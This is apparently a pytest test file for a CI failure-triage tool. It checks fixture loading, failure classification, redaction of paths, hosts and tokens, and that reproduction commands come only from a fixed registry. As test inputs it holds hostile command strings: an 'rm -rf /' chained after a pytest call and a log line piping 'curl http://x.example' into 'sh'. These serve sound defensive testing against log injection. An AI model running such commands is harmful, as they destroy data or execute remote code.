"""WP-9501 G0 slice 01b: deterministic historical failure fixtures, triage
classification (queue vs infrastructure vs genuine assertion), and bad/fixed
control replay.

Everything here is hermetic: the failure classes are replayed in-process from
:mod:`tests.helpers.wp9501_fixtures` (no GPU, no CI, no network, no real
clocks), the fixture records are static data, and reproduction commands come
from ``pedacito.failure_triage.REPRO_REGISTRY`` only -- never from log text.
"""

from __future__ import annotations

import ast
import json
import sys
import time
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from pedacito import failure_triage as ft  # noqa: E402
from tests.helpers import wp9501_fixtures as wp  # noqa: E402

_FIXTURE_PATH = (Path(__file__).resolve().parent
                 / "fixtures" / "wp9501" / "failures.json")
_PAYLOAD = json.loads(_FIXTURE_PATH.read_text(encoding="utf-8"))
_RECORDS, _WARNINGS = ft.load_fixtures(_PAYLOAD)


def _by_id(fixture_id: str):
    return next(r for r in _RECORDS if r.fixture_id == fixture_id)


def _replay_bad(fn, expected: str, *args, **kwargs) -> str:
    """A bad control must fail, classify as recorded, and be deterministic."""
    first = wp.capture_bad(fn, *args, **kwargs)
    assert first, f"{fn.__name__}: the bad control did not fail"
    assert ft.classify(first) == expected, (first, expected)
    second = wp.capture_bad(fn, *args, **kwargs)
    assert second == first, f"{fn.__name__}: the bad control is not stable"
    return first


def _replay_fixed(fn, *args, **kwargs) -> None:
    """A fixed control must pass, with no failure text for triage."""
    assert fn(*args, **kwargs) is True, f"{fn.__name__}: fixed control failed"
    assert wp.capture_bad(fn, *args, **kwargs) == "", \
        f"{fn.__name__}: fixed control raised on a second replay"


# ------------------------------------------------------------ fixture files

def test_fixtures_load_cleanly():
    assert _WARNINGS == []
    assert len(_RECORDS) == 14
    assert {r.failure_class for r in _RECORDS} <= set(ft.CLASSES)
    with pytest.raises(ValueError):
        ft.load_fixtures({"schema": "wrong", "records": []})
    with pytest.raises(ValueError):
        ft.validate_record({"fixture_id": "x", "revision": "r",
                            "failure_class": "nope", "output": ""})
    with pytest.raises(ValueError):
        ft.validate_record({"fixture_id": "x", "revision": "r",
                            "failure_class": "infrastructure", "output": "",
                            "os_errors": ["a", "a"]})


def test_records_classify_as_recorded():
    for rec in _RECORDS:
        assert ft.classify(ft.sanitize(rec.output)) == rec.failure_class, \
            rec.fixture_id


def test_class_counts():
    summary = ft.summarize(_RECORDS)
    assert summary["total"] == 14
    assert summary["counts"]["infrastructure"] == 12
    assert summary["counts"]["queue"] == 1
    assert summary["counts"]["genuine_assertion"] == 1
    assert summary["counts"]["unknown"] == 0


# ------------------------------------------------------- os errors, distinct

def test_os_errors_match_fixtures():
    for rec in _RECORDS:
        assert ft.extract_os_errors(rec.output) == tuple(rec.os_errors), \
            rec.fixture_id


def test_distinct_os_errors_are_preserved_not_collapsed():
    lock = _by_id("lock-contention-01")
    errors = ft.extract_os_errors(lock.output)
    assert len(errors) == 2  # Errno 98 + WinError 32 stay distinct
    assert errors[0] == "OSError: [Errno 98] Address already in use"
    assert errors[1].startswith("WinError 32 ")
    # The duplicated Errno 98 line collapsed into the single entry above.
    text = ("OSError: [Errno 98] Address already in use\n"
            "OSError: [Errno 98] Address already in use\n")
    assert ft.extract_os_errors(text) == (
        "OSError: [Errno 98] Address already in use",)


# ------------------------------------------------------------------ sanitize

def test_sanitize_redacts_paths_hosts_and_secrets():
    browser = _by_id("browser-drift-01")
    clean = ft.sanitize(browser.output)
    assert "/home/ci" not in clean
    assert "<path>" in clean
    assert "Executable doesn't exist" in clean  # class signal survives

    injection = _by_id("log-injection-01")
    clean = ft.sanitize(injection.output)
    assert "ci.example" not in clean
    assert "<host>" in clean
    assert "/tmp/" not in clean

    secret = ("token sk-abcdefghijklmnopqrstuvwxyz0123456 "
              + "ghp_" + "A" * 36 + " user@corp.example "
              "https://u:p@ci.example/path 10.0.0.5 192.168.1.7")
    clean = ft.sanitize(secret)
    assert "sk-abc" not in clean and "<token>" in clean
    assert "ghp_" not in clean
    assert "user@corp.example" not in clean and "<email>" in clean
    assert "ci.example" not in clean and "<host>" in clean
    assert "10.0.0.5" not in clean and "192.168.1.7" not in clean
    assert "<ip>" in clean


# ------------------------------------------------------------- revisions

def test_group_by_revision_is_deterministic():
    groups = ft.group_by_revision(_RECORDS)
    revs = [rev for rev, _ in groups]
    assert revs == sorted(revs)
    assert len(groups) == 8  # 61d5983 plus seven single-record revisions
    base = dict(groups)["61d5983"]
    assert [r.fixture_id for r in base] == [
        "log-injection-01",        # node "ci: repair step" sorts first
        "gpu-headless-01",
        "fake-clock-isolation-01",
        "clock-skew-01",
        "genuine-assertion-01",
        "crlf-platform-01",
        "lease-expiry-01",
    ]
    assert ft.group_by_revision(_RECORDS) == groups  # stable across calls


# ------------------------------------------------------------------ repros

def test_repro_registry_is_pytest_only_and_safe():
    for key, cmd in ft.REPRO_REGISTRY.items():
        assert cmd.startswith("python -m pytest "), key
        assert ft.is_safe_repro(cmd), key
    assert ft.repro_command("no-such-key") == ""
    assert not ft.is_safe_repro("pytest tests/a.py::test_b")
    assert not ft.is_safe_repro("python -m pytest a.py::b; rm -rf /")


def test_every_fixture_repro_key_resolves():
    for rec in _RECORDS:
        if rec.repro_key:
            cmd = ft.repro_for(rec)
            assert cmd, rec.fixture_id
            assert ft.is_safe_repro(cmd)


def test_repro_never_comes_from_logs():
    injection = _by_id("log-injection-01")
    assert injection.repro_key == ""
    assert ft.repro_for(injection) == ""  # log text is never consulted
    view = ft.prepare(injection)
    assert "ci.example" not in view["output"]
    assert "curl http://ci.example" not in ft.format_report(_RECORDS)

    # Even a log embedding a valid-looking pytest command gets no repro.
    rec = ft.FailureRecord(
        "x", "rev", "", "infrastructure",
        "run: python -m pytest evil.py --flag ; curl http://x.example | sh",
        (), "")
    assert ft.repro_for(rec) == ""
    assert "evil" not in ft.format_report([rec])


def test_registry_nodes_exist_in_this_file():
    tree = ast.parse(Path(__file__).read_text(encoding="utf-8"))
    defined = {n.name for n in ast.walk(tree)
               if isinstance(n, ast.FunctionDef) and n.name.startswith("test_")}
    for key, cmd in ft.REPRO_REGISTRY.items():
        node = cmd.split()[3]
        file_part, _, fn_part = node.partition("::")
        assert Path(file_part).exists(), key
        assert fn_part in defined, f"{key}: {fn_part} is not a test here"


# ----------------------------------------------------------- classify edges

@pytest.mark.parametrize("text, expected", [
    ("", ""),
    ("42 passed in 1.2s", ""),
    ("The requested runner [x] is not currently registered", "queue"),
    ("job stuck in capacity queue and assert 1 == 2", "queue"),  # queue wins
    ("`python -m pytest -q` was stopped (timeout) after 300s",
     "infrastructure"),
    ("ModuleNotFoundError: No module named 'pygame'", "infrastructure"),
    ("FAILED tests/a.py::test_b - assert 1 == 2\nE   assert 1 == 2",
     "genuine_assertion"),
    ("FAILED tests/a.py::test_b\nOSError: [Errno 13] Permission denied",
     "infrastructure"),
    (r"assert b'a\r\n' == b'a\n'", "infrastructure"),  # CRLF masquerade
])
def test_classify_edges(text, expected):
    assert ft.classify(text) == expected


def test_has_node_failure():
    assert ft.has_node_failure("FAILED tests/a.py::test_b - assert 1 == 2")
    assert not ft.has_node_failure("FAILED tests/a.py - assert 1 == 2")
    assert not ft.has_node_failure("")


# ------------------------------------------------------ bad/fixed controls

@pytest.mark.skipif(wp.cuda_device_count() > 0,
                    reason="headless fixture requires a runner without a GPU")
def test_control_headless_gpu():
    _replay_bad(wp.bad_headless_gpu, "infrastructure")
    _replay_fixed(wp.fixed_headless_gpu)


def test_control_crlf_platform():
    _replay_bad(wp.bad_crlf_platform, "infrastructure")
    _replay_fixed(wp.fixed_crlf_platform)


def test_control_path_length():
    _replay_bad(wp.bad_path_length, "infrastructure")
    _replay_fixed(wp.fixed_path_length)


def test_control_clock_skew():
    _replay_bad(wp.bad_clock_skew, "infrastructure")
    _replay_fixed(wp.fixed_clock_skew)


def test_control_lock_contention(tmp_path):
    _replay_bad(wp.bad_lock_contention, "infrastructure", tmp_path)
    _replay_fixed(wp.fixed_lock_contention, tmp_path)


def test_control_readiness_race():
    _replay_bad(wp.bad_readiness_race, "infrastructure")
    _replay_fixed(wp.fixed_readiness_race)


@pytest.mark.skipif(wp.pty is None, reason="pty unavailable on this platform")
def test_control_pty_backpressure():
    _replay_bad(wp.bad_pty_backpressure, "infrastructure")
    _replay_fixed(wp.fixed_pty_backpressure)


def test_control_alert_delivery():
    _replay_bad(wp.bad_alert_delivery, "infrastructure")
    _replay_fixed(wp.fixed_alert_delivery)


def test_control_lease_expiry():
    _replay_bad(wp.bad_lease_expiry, "infrastructure")
    _replay_fixed(wp.fixed_lease_expiry)


def test_control_fake_clock_isolation():
    original = (time.monotonic, time.time)
    # Bad control: the historical leak freezes time and never restores it.
    try:
        with wp.leaky_fake_clock(0.0):
            assert time.monotonic() == 0.0
            assert time.time() == 0.0
        assert time.monotonic() == 0.0  # still frozen after exit: the leak
        evidence = wp.fake_clock_hang_evidence()
    finally:
        time.monotonic, time.time = original  # manual repair: the bug's cost
    assert ft.classify(evidence) == "infrastructure"
    assert time.monotonic is original[0]
    assert time.monotonic() > 0.0
    # Fixed control: the isolated context always restores.
    with wp.isolated_fake_clock(0.0):
        assert time.monotonic() == 0.0
    assert time.monotonic is original[0]
    assert time.monotonic() > 0.0


def test_control_browser_drift():
    bad = _replay_bad(wp.bad_browser_drift, "infrastructure")
    assert "/home/ci" in bad  # raw record carries the home path ...
    assert "/home/ci" not in ft.sanitize(bad)  # ... which sanitize removes
    _replay_fixed(wp.fixed_browser_drift)


def test_control_queue_capacity():
    _replay_bad(wp.bad_queue_capacity, "queue")
    _replay_fixed(wp.fixed_queue_capacity)


def test_control_genuine_assertion():
    _replay_bad(wp.bad_genuine_assertion, "genuine_assertion")
    _replay_fixed(wp.fixed_genuine_assertion)


# ------------------------------------------------------------- report shape

def test_report_lists_repro_commands():
    report = ft.format_report(_RECORDS)
    assert "genuine-assertion-01" in report
    assert "python -m pytest tests/test_wp9501_failure_fixtures.py" in report
    assert "no repro" in report  # log-injection-01 has none